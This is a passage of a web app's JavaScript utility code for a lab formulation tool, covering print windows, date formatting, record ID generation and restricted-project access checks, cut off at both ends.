  const targets = [el];
  if (isRow) { try { el.querySelectorAll(':scope > td, :scope > th').forEach(td => targets.push(td)); } catch (_) {} }
  const prev = _flFlashState.get(el);
  if (prev) { clearTimeout(prev.t1); clearTimeout(prev.t2); }
  const saved = prev ? prev.saved
    : targets.map(t => ({ t, bg: t.style.backgroundColor, full: t.style.background, tr: t.style.transition, bs: t.style.boxShadow }));
  // A "background: var(--x, #hex)" shorthand reads back as an empty background-color, so putting that
  // back wiped the tint (Test Analytics' pass/fail cells went white after a Back flash, 56x): restore the shorthand then.
  const putBack = (sv) => { if (!sv.bg && sv.full) sv.t.style.background = sv.full; else sv.t.style.backgroundColor = sv.bg; };
  const m = /([\d.]+)\s*(ms|s)/.exec(String(transition || ''));
  const fadeMs = m ? Math.round(parseFloat(m[1]) * (m[2] === 's' ? 1000 : 1)) : 1200;
  // In at FULL strength (no fade-in: the old 1.4 s fade-in was cut off at
  // 0.7 s, so the colour never arrived), hold, then fade back out.
  saved.forEach(sv => { sv.t.style.transition = 'none'; sv.t.style.backgroundColor = color; });
  // Non-table elements (chips, cards) also get a ring, which reads on any tint.
  if (!isRow) el.style.boxShadow = '0 0 0 2px #f59e0b';
  const state = { saved };
  state.t1 = setTimeout(() => {
    saved.forEach(sv => {
      sv.t.style.transition = `background-color ${fadeMs}ms ease-out, box-shadow ${fadeMs}ms ease-out`;
      putBack(sv);
      if (sv.t === el && !isRow) sv.t.style.boxShadow = sv.bs;
    });
  }, ms);
  state.t2 = setTimeout(() => {
    saved.forEach(sv => { sv.t.style.transition = sv.tr; });
    if (_flFlashState.get(el) === state) _flFlashState.delete(el);
  }, ms + fadeMs + 60);
  _flFlashState.set(el, state);
}

let _flashRowToken = 0;
function flashNewRow(id, cls) {
  if (!id) return;
  const flashCls = cls || 'fl-row-flash';
  const myToken = ++_flashRowToken;
  let tries = 0;
  const sel = (typeof CSS !== 'undefined' && CSS.escape) ? CSS.escape(String(id)) : String(id);
  const attempt = () => {
    if (myToken !== _flashRowToken) return;            // superseded by a newer add
    // A list renders several view-mode containers at once (table / cards / group)
    // with the inactive ones display:none — so the SAME data-row-id can match more
    // than one element, and the first in DOM order may be the hidden one (zero-size
    // rect → scrollIntoView no-ops, flash invisible). Pick the laid-out (visible)
    // match: a display:none element has a zero-height bounding box.
    const els = document.querySelectorAll('[data-row-id="' + sel + '"]');
    let el = null;
    for (let i = 0; i < els.length; i++) {
      if (els[i].getBoundingClientRect().height > 0) { el = els[i]; break; }
    }
    if (el) {
      const r = el.getBoundingClientRect();
      const vh = window.innerHeight || document.documentElement.clientHeight;
      if (r.top < 60 || r.bottom > vh - 20) {
        try { el.scrollIntoView({ block: 'center', behavior: 'smooth' }); } catch (_) { try { el.scrollIntoView(); } catch (__) {} }
      }
      el.classList.remove(flashCls); void el.offsetWidth;   // restart the animation if re-added
      el.classList.add(flashCls);
      setTimeout(() => el.classList.remove(flashCls), 2000);
      return;
    }
    if (++tries < 12 && typeof requestAnimationFrame === 'function') requestAnimationFrame(attempt);
  };
  if (typeof requestAnimationFrame === 'function') requestAnimationFrame(attempt); else attempt();
}

// The window a print opens in (labels, table prints, spec sheets, the reorder list, the analysis report). When the
// browser blocks the pop-up (Safari, locked-down company browsers, the desktop app's preview pane) the print used to
// stop at a toast. Now it falls back to a hidden frame in this page: it takes document.write and print() like the
// window, so each caller's own "print on load" script runs there and the print dialog opens over the app. The frame
// goes after printing, or when the next print starts. null only when neither can be made.
let _flPrintFrame = null;
// Open an outside site in its own tab. Where the page can't open one (an embedded browser such as the Claude app's
// pane, which followed the link in place and replaced the app), the app stays and a toast says where to go
// (Jun, 1 Nov). Cmd / Ctrl / Shift-click and a middle click keep the browser's own handling.
function flOpenExternal(e, url) {
  if (e) {
    e.stopPropagation();
    if (e.metaKey || e.ctrlKey || e.shiftKey || e.button === 1) return true;
    e.preventDefault();
  }
  let w = null;
  try { w = window.open(url, '_blank'); } catch (_) { w = null; }
  if (w) { try { w.opener = null; } catch (_) {} }
  else if (typeof toast === 'function') toast((globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.message.toast.7db5fa29e8", { defaultValue: "This window can't open a new tab: visit {{p0}} in your browser.", p0: String(url).replace(/^https?:\/\//, '').replace(/\/$/, '') }) : (`This window can't open a new tab: visit ${String(url).replace(/^https?:\/\//, '').replace(/\/$/, '')} in your browser.`)));
  return false;
}
function flOpenPrintWindow(features) {
  let win = null;
  try { win = window.open('', '_blank', features || ''); } catch (_) { win = null; }
  if (win) return win;
  try {
    if (_flPrintFrame) _flPrintFrame.remove();
    const f = document.createElement('iframe');
    f.className = 'fl-print-frame';
    f.setAttribute('aria-hidden', 'true');
    f.tabIndex = -1;
    f.style.cssText = 'position:fixed;right:0;bottom:0;width:0;height:0;border:0';
    document.body.appendChild(f);
    _flPrintFrame = f;
    return f.contentWindow;
  } catch (_) { return null; }
}
// Script-opened print windows (labels, table prints, reorder list, entity report
// prints) are bare `about:blank` popups: once the print dialog is dismissed there
// is no visible way out on mobile (no address bar chrome, no close affordance).
// Inject a floating Print + Done bar so there's always an exit. Done closes the
// window — allowed because these are script-opened — with a navigate-away fallback
// for the odd mobile browser that refuses to close a tab. Hidden via @media print
// so it never appears on the printout. Call right after `win.document.close()`.
// Idempotent and fully guarded: a print must never throw.
function flPreparePrintWindow(win) {
  try {
    if (!win || !win.document || !win.document.body) return;
    const doc = win.document;
    // The hidden-frame fallback (flOpenPrintWindow): gone once the print dialog closes.
    const frame = _flPrintFrame && _flPrintFrame.contentWindow === win ? _flPrintFrame : null;
    if (frame) win.addEventListener('afterprint', function () { setTimeout(function () { if (_flPrintFrame === frame) { frame.remove(); _flPrintFrame = null; } }, 0); });
    if (doc.getElementById('fl-print-exitbar')) return;   // idempotent
    const style = doc.createElement('style');
    style.textContent =
      '.fl-print-exitbar{position:fixed;top:0;left:0;right:0;z-index:2147483647;display:flex;gap:8px;' +
      'justify-content:flex-end;align-items:center;padding:10px 14px;background:rgba(255,255,255,.97);' +
      'border-bottom:1px solid var(--dk-line-soft, #e2e8f0);-webkit-backdrop-filter:blur(6px);backdrop-filter:blur(6px)}' +
      '.fl-print-exitbar button{font:600 14px/1 -apple-system,BlinkMacSystemFont,"Segoe UI",sans-serif;' +
      'padding:10px 16px;border-radius:8px;border:1px solid var(--dk-line, #cbd5e1);background:var(--dk-surface, #fff);color:var(--dk-text, #1e293b);' +
      'cursor:pointer;min-height:42px;-webkit-appearance:none}' +
      '.fl-print-exitbar .fl-print-done{background:#2563eb;border-color:#2563eb;color:#fff}' +
      'body{padding-top:72px!important}' +
      '@media print{.fl-print-exitbar{display:none!important}body{padding-top:0!important}}';
    (doc.head || doc.body).appendChild(style);
    // Page number + TTLab mark in the bottom margin for a print that has none of its own (lists, Equipment, reorder
    // list, Help...): page-margin content also keeps Chrome's footer, the popup's "about:blank", off the page (11-08).
    const own = Array.prototype.some.call(doc.querySelectorAll('style'), s => /@bottom-/.test(s.textContent || ''));
    if (!own && typeof flPrintPageCss === 'function') { const pg = doc.createElement('style'); pg.id = 'fl-print-page-css'; pg.textContent = flPrintPageCss(); (doc.head || doc.body).appendChild(pg); }
    const bar = doc.createElement('div');
    bar.id = 'fl-print-exitbar';
    bar.className = 'fl-print-exitbar';
    bar.setAttribute('role', 'toolbar');
    bar.setAttribute('aria-label', (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.js.text.3401767c48", { defaultValue: "Print controls" }) : ('Print controls')));
    bar.innerHTML = (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.html.template.385f5fc453", { defaultValue: "<button type=\"button\" class=\"fl-print-go\">Print</button><button type=\"button\" class=\"fl-print-done\">Done</button>" }) : ('<button type="button" class="fl-print-go">Print</button>' +
      '<button type="button" class="fl-print-done">Done</button>'));
    doc.body.insertBefore(bar, doc.body.firstChild);
    // EX1: a print of a restricted project's records carries the mark at the top of its first page.
    // ES1: the Signatures block at the end of what prints.
    if (_flPendingSign && Date.now() - _flPendingSign.at < 10000 && !doc.querySelector('.fl-sig-block')) {
      const sig = flSignatureBlockHtml(_flPendingSign.records);
      if (sig) { const box = doc.createElement('div'); box.innerHTML = sig; doc.body.appendChild(box.firstChild); }
    }
    _flPendingSign = null;
    const mark = _flPendingMark && Date.now() - _flPendingMark.at < 10000 ? _flPendingMark.text : '';
    if (mark && !doc.querySelector('.fl-restricted-band')) {
      const band = doc.createElement('div');
      band.innerHTML = flRestrictedMarkHtml(_flPendingMark.records);
      if (band.firstChild) doc.body.insertBefore(band.firstChild, bar.nextSibling);
    }
    _flPendingMark = null;
    const go = bar.querySelector('.fl-print-go');
    const done = bar.querySelector('.fl-print-done');
    if (go) go.addEventListener('click', function () { try { win.print(); } catch (_) {} });
    if (done) done.addEventListener('click', function () {
      try { win.close(); } catch (_) {}
      // Mobile browsers that won't close a script tab: blank the page so the user
      // isn't stranded on the printout, then they can use browser back/close.
      setTimeout(function () { try { if (!win.closed) win.location.replace('about:blank'); } catch (_) {} }, 150);
    });
  } catch (_) { /* printing must never throw */ }
}
// Date + local time (no seconds), e.g. "Jun 13, 2026, 3:42 PM" — for the
// Activity/audit log, where same-day events need their time to be distinguishable
// and ordered. Falls back to the date-only form on a bad/unparseable value.
function _flFmtApi() {
  try { return (typeof window !== 'undefined' && window.FL_I18N) || (typeof globalThis !== 'undefined' && globalThis.FL_I18N) || null; } catch (_) { return null; }
}
function flFormatDate(value, options) {
  if (value === null || value === undefined || value === '') return '';
  try { const api = _flFmtApi(); if (api && typeof api.formatDate === 'function') return api.formatDate(value, options); } catch (_) {}
  try {
    const d = value instanceof Date ? value : new Date(value);
    if (isNaN(d.getTime())) return String(value);
    return d.toLocaleString(undefined, options || { year: 'numeric', month: 'short', day: 'numeric' });
  } catch (_) { return String(value); }
}
function flFormatTime(value, options) {
  const o = options || { hour: '2-digit', minute: '2-digit' };
  if (value === null || value === undefined || value === '') return '';
  try { const api = _flFmtApi(); if (api && typeof api.formatDate === 'function') return api.formatDate(value, o); } catch (_) {}
  try {
    const d = value instanceof Date ? value : new Date(value);
    if (isNaN(d.getTime())) return String(value);
    return d.toLocaleTimeString(undefined, o);
  } catch (_) { return String(value); }
}
function flFormatNumber(value, options) {
  if (value === null || value === undefined || value === '') return '';
  try { const api = _flFmtApi(); if (api && typeof api.formatNumber === 'function') return api.formatNumber(value, options); } catch (_) {}
  try { return Number(value).toLocaleString(undefined, options || {}); } catch (_) { return String(value); }
}
function shortDateTime(iso) {
  if (!iso) return '—';
  const d = new Date(iso);
  if (isNaN(d.getTime())) return shortDate(iso);
  try {
    return flFormatDate(d, { year: 'numeric', month: 'short', day: 'numeric', hour: 'numeric', minute: '2-digit' });
  } catch (_) { return shortDate(iso); }
}

// Browser's current UTC offset as a label, e.g. "UTC-05:00". Captured at
// entry time so a recorded event time stays unambiguous later (no TZ
// picker — local-first single-user app). Stored alongside optional
// prepared/test times on batch / sample / test records.
function _eventTzOffset() {
  const mins = -new Date().getTimezoneOffset();
  const sign = mins >= 0 ? '+' : '-';
  const a = Math.abs(mins);
  return `UTC${sign}${String(Math.floor(a / 60)).padStart(2, '0')}:${String(a % 60).padStart(2, '0')}`;
}
// Combine an optional date + time for display: "2026-05-25 14:30" or
// just "2026-05-25" (or "—"). Pure formatting, no timezone math.
function _fmtDateTime(date, time) {
  if (!date) return '—';
  return time ? `${date} ${time}` : date;
}
function now() { return new Date().toISOString(); }

// Who added a file (12s): the signed-in account in Pro; in Free a name set as
// the audit actor, else nothing — a generic 'user' says nothing. Stamped as
// `addedBy` on every attachment / document when it is created.
function flFileAddedBy() {
  const a = (typeof _currentActor === 'function') ? _currentActor() : '';
  return (a && a !== 'user') ? a : null;
}
// The person's name for a file's `addedBy` (Jun, 23 Nov: "added by should use name"). `addedBy` stays the account's
// email: it is who they are, what the Documents page filters on, and what the MCP returns. The name is kept beside it
// at upload (`addedByName`); for a file from before, it is looked up: the person signed in, else anyone the trail on
// this device names. No name found: the email, as before.
let _flActorNames = { n: -1, map: null };
function flNameForAccount(email) {
  const key = String(email || '').trim().toLowerCase();
  if (!key) return '';
  try {
    const p = typeof window !== 'undefined' ? window.__pro : null, u = p && p.getCurrentUser ? p.getCurrentUser() : null;
    if (u && u.displayName && String(u.email || '').toLowerCase() === key) return u.displayName;
  } catch (_) {}
  // The workspace's members (js/combo.js keeps the list, 30 s per workspace): their display names (24 Nov).
  try {
    if (typeof _flLoadMembers === 'function') _flLoadMembers();
    const ms = (typeof _flMembers !== 'undefined' && Array.isArray(_flMembers)) ? _flMembers : [];
    const m = ms.find(x => x && String(x.email || '').toLowerCase() === key);
    if (m && m.name && String(m.name).toLowerCase() !== key) return m.name;
  } catch (_) {}
  try {
    const log = (typeof db !== 'undefined' && db && Array.isArray(db.auditLog)) ? db.auditLog : [];
    if (_flActorNames.n !== log.length) {
      const map = new Map();
      log.forEach(e => { const k = e && e.actor ? String(e.actor).toLowerCase() : ''; if (k && e.actorName && !map.has(k)) map.set(k, e.actorName); });
      _flActorNames = { n: log.length, map };
    }
    return _flActorNames.map.get(key) || '';
  } catch (_) { return ''; }
}
// The name to keep with a new file: only when it differs from the account (a Free actor name is already the name).
function flFileAddedByName() {
  const by = flFileAddedBy(), name = (typeof flMyName === 'function') ? flMyName() : '';
  return (by && name && name !== by) ? name : null;
}
// "Added by Ana Ruiz · Oct 2, 2026, 4:00 PM" under a file's name, the account's email on hover. Files from
// before 12s have no addedBy: then just the time ("Added Oct 2, 2026, …").
function flFileAddedHtml(by, at, name) {
  const when = at ? shortDateTime(at) : '';
  if (!by && !when) return '';
  const who = by ? (name || flNameForAccount(by) || by) : '';
  const txt = by ? flMsg('ui.util.added_by', { who: esc(who) }, `Added by ${esc(who)}`) + (when ? ' · ' + esc(when) : '') : flMsg('ui.util.added', { when: esc(when) }, `Added ${esc(when)}`);
  const tip = by && who !== by ? `${txt} (${esc(by)})` : txt;
  return `<span class="fl-file-added" style="display:block;font-size:11px;font-weight:400;color:var(--text-muted);overflow:hidden;text-overflow:ellipsis;white-space:nowrap" title="${tip}">${txt}</span>`;
}

function uid() {
  return Date.now().toString(36) + Math.random().toString(36).slice(2, 7);
}

// Generate a human-readable sequential ID: ING-0001, FORM-0003, etc.
// Only counts canonical-shape UIDs (`PREFIX-NNNN`). Children like
// `BATCH-0004-A` or `SAMP-0006.1` are deliberately ignored so derived
// records don't pollute the top-level counter (otherwise the global
// counter would skip slots when a child UID happens to outrank the
// largest top-level sibling).
// A UID is never reused (build 35l). It used to count up from the highest one
// still LIVE, so deleting the newest record freed its number: delete FORM-0005,
// create a formula, and the new one was FORM-0005 too. Every label, barcode,
// printed report and export that said FORM-0005 then opened the wrong record,
// and restoring the original brought it back as "FORM-0005-restored". Now a
// record in Trash keeps its number, and a purged one leaves a high-water mark
// (db.uidHighWater, per prefix, synced workspace-wide with the Lab defaults).
function genUid(prefix, list) {
  const canonical = new RegExp(`^${prefix}-(\\d+)$`);
  const nums = list
    .map(x => (x.uid || '').match(canonical))
    .filter(Boolean)
    .map(m => parseInt(m[1], 10));
  const top = Math.max(nums.length ? Math.max(...nums) : 0, _uidTrashTop(canonical), _uidHighWater(prefix), _uidServerTop(prefix));
  return `${prefix}-${String(top + 1).padStart(4, '0')}`;
}
// Every record sitting in Trash, cascade children included.
function _uidTrashItems() {
  const out = [];
  try {
    ((typeof db !== 'undefined' && db && db.trash) || []).forEach(e => {
      if (!e) return;
      if (e.item) out.push(e.item);
      (e.children || []).forEach(ch => { if (ch && ch.item) out.push(ch.item); });
    });
  } catch (_) {}
  return out;
}
function _uidTrashTop(canonical) {
  let top = 0;
  _uidTrashItems().forEach(it => { const m = typeof it.uid === 'string' && it.uid.match(canonical); if (m) top = Math.max(top, parseInt(m[1], 10)); });
  return top;
}
function _uidHighWater(prefix) {
  try { const n = +((typeof db !== 'undefined' && db && db.uidHighWater) || {})[prefix]; return isFinite(n) && n > 0 ? n : 0; } catch (_) { return 0; }
}
// UID1 (0153): behind a Team wall the device can't see every number; js/pro asks the server for the highest
// one per prefix (fl_uid_tops) and leaves it here, for this workspace only. Elsewhere it's null: no change.
// Who is signed in (Pro / Team): the account id, and the name to write into "Prepared by" and the like
// (the display name, else the email). Free and local: no one, so nothing is filled in.
function flMyUserId() {
  try { const p = typeof window !== 'undefined' ? window.__pro : null; const u = p && p.getCurrentUser ? p.getCurrentUser() : null; return (u && u.userId) || null; } catch (_) { return null; }
}
function flMyName() {
  try { const p = typeof window !== 'undefined' ? window.__pro : null; const u = p && p.getCurrentUser ? p.getCurrentUser() : null; return u ? (u.displayName || u.email || '') : ''; } catch (_) { return ''; }
}
// A formula's cost basis (kg / lb …) and % basis (weight / volume / amount) are each person's own view
// (Jun, 18 Oct), per formula, in the synced view pref 'formlab_fml_basis'; the formula's saved value is the
// default for anyone who hasn't chosen.
function _flFmlBasisPrefs() {
  try { const o = JSON.parse(localStorage.getItem('formlab_fml_basis') || '{}'); return o && typeof o === 'object' && !Array.isArray(o) ? o : {}; } catch (_) { return {}; }
}
function flCostBasisFor(f) { const p = f && _flFmlBasisPrefs()[f.id]; return (p && p.cost) || (f && f.costBasisUnit) || 'kg'; }
function flPercentBasisFor(f) { const p = f && _flFmlBasisPrefs()[f.id]; return (p && p.pct) || (f && f.percentBasis) || null; }
function flSetFmlBasis(fid, which, val) {
  const all = _flFmlBasisPrefs();
  all[fid] = Object.assign({}, all[fid], { [which]: val });
  saveViewPref('formlab_fml_basis', JSON.stringify(all));
}
// ---- Crossing a restricted project's wall (2F, Jun 19 Oct: "rule"; the server's guard is 0157) ----
// Only someone holding wall.cross_copy (owner, lab managers) may take a record out of a restricted project or
// tie it to anything outside it: a sub-formula, a DOE design's formulas, a blend's sources. Moving INTO one is
// fine for its staff; ties that already exist are left alone. Pro / Free (no capability list): never blocked.
const FL_WALL_CROSS_MSG = flMsg('ui.util.wall_cross', null, "Only the owner or a lab manager can take a record out of a restricted project, or tie it to anything outside it.");
function _flRestrictedIds() {
  return new Set(((typeof db !== 'undefined' && db && db.projects) || []).filter(p => p && p.restricted === true).map(p => p.id));
}
function flCanCrossWalls() {
  const c = typeof window !== 'undefined' ? window.flMyCaps : null;
  return !Array.isArray(c) || c.indexOf('wall.cross_copy') >= 0;
}
// The sub-formula pickers (a 2F leftover, Jun 19 Oct): a restricted project's formula shows locked, with the reason,
// when using it here would tie it outside its project and the person may not cross walls. It used to be offered and
// then refused at save. A tie the formula already has stays (the server leaves existing ties alone). null = allowed.
function flSubFormulaWallGate(candidate, parentProjectId, alreadyUsed) {
  if (!candidate || alreadyUsed || flCanCrossWalls()) return null;
  const cp = candidate.projectId || '';
  if (!cp || cp === (parentProjectId || '') || !_flRestrictedIds().has(cp)) return null;
  return { ok: false, reason: flMsg('ui.util.wall_subformula', null, "In a restricted project: only the owner or a lab manager can use it outside it") };
}
// The project of the formula being edited: the form's Project field, else the saved formula's.
function flFormProjectId(parentId) {
  const el = typeof document !== 'undefined' ? document.getElementById('ff-project') : null;
  if (el) return el.value || '';
  const f = parentId && typeof db !== 'undefined' && db ? (db.formulations || []).find(x => x && x.id === parentId) : null;
  return (f && f.projectId) || '';
}
// ---- The restricted marker (Jun, 19 Oct: "mark private formulas/projects") ----
// A small lock beside a restricted project's name wherever it labels a record, on the page of a record inside one,
// and "(restricted)" in project pickers, so its staff, the owner and lab managers know a record is behind a wall
// before they copy, move, export or share it. Only people who can see the project ever hold it (the server sends
// it to no one else), and Pro and Free never restrict, so nothing shows there.
const FL_RESTRICTED_TIP = flMsg('ui.util.restricted_tip', null, "Restricted: only its staff, the owner, lab managers and auditors see it");
function _flProjOf(p) {
  return typeof p === 'string' ? (p && typeof db !== 'undefined' && db ? (db.projects || []).find(x => x && x.id === p) || null : null) : (p || null);
}
function flProjRestricted(p) { p = _flProjOf(p); return !!(p && p.restricted === true); }
// The lock itself. lead = before a word (no space in front, a little after).
function flLockHtml(tip, lead) {
  return `${lead ? '' : ' '}<img class="svg-icon proj-lock${lead ? ' lead' : ''}" src="icns-svg/actions/lock.svg?v=506eb4f3db" alt="Restricted" title="${esc(tip || FL_RESTRICTED_TIP)}">`;
}
function flProjLockHtml(p, tip) { return flProjRestricted(p) ? flLockHtml(tip) : ''; }
// After a record's own title: names the project it's restricted by.
function flRecordLockHtml(p, lead) {
  p = _flProjOf(p);
  return flProjRestricted(p) ? flLockHtml(`In ${p.name || p.uid || 'a project'}, which is restricted: only its staff, the owner, lab managers and auditors see it`, lead) : '';
}
// The fallback (Jun, 19 Oct): in a list the lock sits on the project label; where that view hides the project (a
// hidden Project column, a card without its project line) it moves to the record's name, so a restricted row is never
// unmarked and never marked twice.
// lead: before the name (a table cell cuts a long name off with "…", and the lock with it).
function flNameLockHtml(p, projectShown, lead) { return projectShown ? '' : flRecordLockHtml(p, lead); }
function flColShown(view, col) {
  try { const c = typeof getColConfig === 'function' ? getColConfig(view) : null; return !(c && Array.isArray(c.hidden) && c.hidden.includes(col)); } catch (_) { return true; }
}
// Tables (Jun, 19 Oct: "maybe put lock in ID column if displayed?"): the lock goes on the project if that column is
// shown, else after the ID chip if the ID column is shown (first column, short, never cut off), else before the name.
function flRowLockSpot(view, projCol) { return flColShown(view, projCol || 'projectName') ? 'project' : flColShown(view, 'uid') ? 'id' : 'name'; }
// A project in a native <select>, where an option can't hold the icon.
function flProjOptionLabel(p) { p = _flProjOf(p); return p ? (p.name || p.uid || '') + (p.restricted === true ? ' (restricted)' : '') : ''; }
// The project a record belongs to (a batch or sample through its formula, as the server stamps it).
function flRecordProject(kind, rec) {
  if (!rec) return '';
  if (kind === 'formulation' || kind === 'doeDesign' || kind === 'project') return kind === 'project' ? rec.id : (rec.projectId || '');
  if (rec.projectId) return rec.projectId;
  const f = rec.formulationId && ((db && db.formulations) || []).find(x => x && x.id === rec.formulationId);
  if (f) return f.projectId || '';
  const b = rec.batchId && ((db && db.batches) || []).find(x => x && x.id === rec.batchId);
  return b ? flRecordProject('batch', b) : '';
}
// What a change would cross: { out, into, ties } or null. before = the record now (null when new).
function flWallCrossOf(kind, before, after) {
  const R = _flRestrictedIds();
  if (!R.size || !after) return null;
  const pa = flRecordProject(kind, after) || '';
  const res = { out: null, into: null, ties: [] };
  if (before) {
    const pb = flRecordProject(kind, before) || '';
    if (pb !== pa) { if (R.has(pb)) res.out = pb; if (R.has(pa)) res.into = pa; }
  }
  const refs = r => !r ? [] : kind === 'formulation' ? (r.composition || []).map(c => c && c.formulationId).filter(Boolean)
    : kind === 'doeDesign' ? (r.formulationIds || []).filter(Boolean)
    : (r.sourceBlend || []).map(x => x && x.batchId).filter(Boolean);
  const had = new Set(refs(before));
  refs(after).forEach(id => {
    if (had.has(id)) return;
    const viaFormula = kind === 'formulation' || kind === 'doeDesign';
    const t = ((viaFormula ? db.formulations : db.batches) || []).find(x => x && x.id === id);
    const tp = t ? flRecordProject(viaFormula ? 'formulation' : 'batch', t) : '';
    if (tp && R.has(tp) && tp !== pa) res.ties.push(id);
  });
  return (res.out || res.into || res.ties.length) ? res : null;
}
// MV1 (Jun, 21 Oct): open records that would still point at formulas moving INTO a restricted project. After the
// move they show the formula's id (never its name or contents) to people outside it: DOE designs that list it, and
// formulas that use it as a sub-formula (found by the extended leak canary). ids = the formulas moving; target = the
// restricted project; skip = DOE designs moving along with them.
function flOpenRefsInto(ids, target, skip) {
  const S = new Set(ids || []), K = new Set(skip || []);
  const live = r => r && !r._trashed && !r.deletedAt && (r.projectId || '') !== target;
  return {
    designs: (db.doeDesigns || []).filter(d => live(d) && !K.has(d.id) && (d.formulationIds || []).some(id => S.has(id))),
    formulas: (db.formulations || []).filter(x => live(x) && !S.has(x.id) && (x.composition || []).some(c => c && S.has(c.formulationId))),
  };
}
// The list and the choice, for the move confirm. The DOE designs can drop the moving formulas (ticked); a formula
// that uses one as a sub-formula keeps it (removing a recipe row would change that formula), by reference only.
function flOpenRefsHtml(refs, boxId) {
  const nm = r => esc(r.uid || r.name || 'a record');
  const parts = [];
  if (refs.designs.length) parts.push(`<div>Listed in ${refs.designs.length === 1 ? 'the open DOE design' : refs.designs.length + ' open DOE designs:'} <strong>${refs.designs.slice(0, 4).map(nm).join(', ')}${refs.designs.length > 4 ? ' and ' + (refs.designs.length - 4) + ' more' : ''}</strong>.</div>
    <label style="display:flex;gap:8px;align-items:flex-start;margin-top:6px;font-size:12.5px;text-transform:none;letter-spacing:0;font-weight:400;cursor:pointer">
      <input type="checkbox" id="${boxId}" checked style="margin-top:2px"> <span>Remove ${refs.designs.length === 1 ? 'it from that design' : 'them from those designs'} as part of the move (logged)</span></label>`);
  if (refs.formulas.length) parts.push(`<div style="margin-top:6px">Used as a sub-formula in <strong>${refs.formulas.slice(0, 4).map(nm).join(', ')}${refs.formulas.length > 4 ? ' and ' + (refs.formulas.length - 4) + ' more' : ''}</strong>. ${refs.formulas.length === 1 ? 'It keeps' : 'They keep'} using it: people outside see its ID there, never its contents.</div>`);
  if (!parts.length) return '';
  return `<div class="fl-move-refs" style="margin-top:10px;padding:9px 11px;border:1px solid var(--dk-amber-line, #fcd34d);background:var(--dk-amber-bg, #fffbeb);border-radius:8px;font-size:12.5px;line-height:1.5">
    <div style="font-weight:600;margin-bottom:4px">Open records still point at what you are moving</div>${parts.join('')}
    ${refs.designs.length ? '<div style="margin-top:6px;color:var(--text-muted)">Unticked, the designs keep listing it, and people outside the project see its ID there.</div>' : ''}</div>`;
}
// Take the moving formulas out of those DOE designs, each logged under the design.
function flRemoveFromDesigns(designs, ids, projectName) {
  const S = new Set(ids || []);
  (designs || []).forEach(d => {
    const left = (d.formulationIds || []).filter(id => !S.has(id));
    if (left.length === (d.formulationIds || []).length) return;
    try {
      updateDoeDesign(d.id, { formulationIds: left });
      if (typeof _audit === 'function') _audit('update', 'doeDesign', d.id, `Removed ${(d.formulationIds || []).length - left.length} formula${(d.formulationIds || []).length - left.length === 1 ? '' : 's'} from "${d.name || d.uid || 'a design'}": moved into ${projectName || 'a restricted project'}`);
    } catch (e) { console.warn('[move refs]', e); }
  });
}
// The refusal for someone who may not cross, or null.
function flWallCrossBlocked(kind, before, after) {
  const x = flWallCrossOf(kind, before, after);
  if (!x || !(x.out || x.ties.length) || flCanCrossWalls()) return null;
  return x.out ? FL_WALL_CROSS_MSG : flWallTieMsg(kind, x.ties);
}
// A new tie only (Jun, 30 Oct: Kai's Start from copied a formula whose sub-formula sits in another restricted
// project, and "take a record out" said nothing he had done): name what it would use, where it is, and the way out.
function flWallTieText(kind, ties) {
  const viaFormula = kind === 'formulation' || kind === 'doeDesign';
  const recs = (ties || []).map(id => ((viaFormula ? db.formulations : db.batches) || []).find(x => x && x.id === id)).filter(Boolean);
  if (!recs.length) return '';
  const t = recs[0];
  const pid = flRecordProject(viaFormula ? 'formulation' : 'batch', t);
  const p = ((db && db.projects) || []).find(x => x && x.id === pid);
  const what = `${t.uid || t.name || (viaFormula ? (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.ui.var.266448fb20", { defaultValue: "A formula" }) : ('A formula')) : (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.ui.var.a34a7eed75", { defaultValue: "A batch" }) : ('A batch')))}${t.uid && t.name ? ' · ' + t.name : ''}${recs.length > 1 ? (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.ui.var.33b676d23e", { defaultValue: "(and {{p0}} more)", p0: recs.length - 1 }) : (` (and ${recs.length - 1} more)`)) : ''}`;
  return `${what} is in ${p ? p.name || p.uid : 'a restricted project'}, a restricted project. Only the owner or a lab manager can use a restricted project's ${viaFormula ? 'formula' : 'batch'} outside it.`;
}
function flWallTieMsg(kind, ties) {
  const text = flWallTieText(kind, ties);
  if (!text) return FL_WALL_CROSS_MSG;
  const fix = kind === 'formulation' ? flMsg('ui.util.fix_remove_row', null, "Remove that row from the composition to save.") : kind === 'doeDesign' ? flMsg('ui.util.fix_leave_formula', null, "Leave that formula out of the design to save.") : flMsg('ui.util.fix_leave_batch', null, "Leave that batch out of the blend to save.");
  return `${text} ${fix}`;
}
function _uidServerTop(prefix) {
  try { const n = +((typeof window !== 'undefined' && window.flUidServerTops) || {})[prefix]; return isFinite(n) && n > 0 ? n : 0; } catch (_) { return 0; }
}
// A process step's conditions as inline chips (35t): duration, temperature and
// mixing speed. The formula / batch step lists never showed a step's RPM (the
// editor saves it, the preset page shows it), and every list used a truthy
// test, so a 0 °C step (chilling, ice bath) showed no temperature at all.
function flHasNum(v) { return v != null && v !== '' && isFinite(parseFloat(v)); }
function flStepCondHtml(s) {
  if (!s) return '';
  return [
    flHasNum(s.duration) && +s.duration ? `<span>⏱︎ ${esc(String(s.duration))} min</span>` : '',
    flHasNum(s.temperature) ? `<span>${esc(String(s.temperature))}°C</span>` : '',
    flHasNum(s.rpm) && +s.rpm ? `<span title="Mixing speed"><span class="fl-ar fl-redo" aria-hidden="true"></span> ${esc(String(s.rpm))} RPM</span>` : '',
  ].join('');
}

// ---- References to records in Trash (build 35m) ----
// A batch, sample or report whose formula was deleted showed "Formula —", and
// its cost "no ingredient prices": nothing said the formula was in Trash, one
// click from coming back. These name what is missing and offer the way back.
function flTrashEntryFor(type, id) {
  if (!id || typeof db === 'undefined' || !db) return null;
  const e = (db.trash || []).find(e => e && e.type === type && e.item && e.item.id === id) || null;
  if (!e && typeof _flFetchTrashOnce === 'function') _flFetchTrashOnce();
  return e;
}
// Restoring is the Trash view's rule: anyone, except a viewer in a shared workspace.
function _flCanRestore() {
  try {
    const u = window.__pro && window.__pro.getCurrentUser && window.__pro.getCurrentUser();
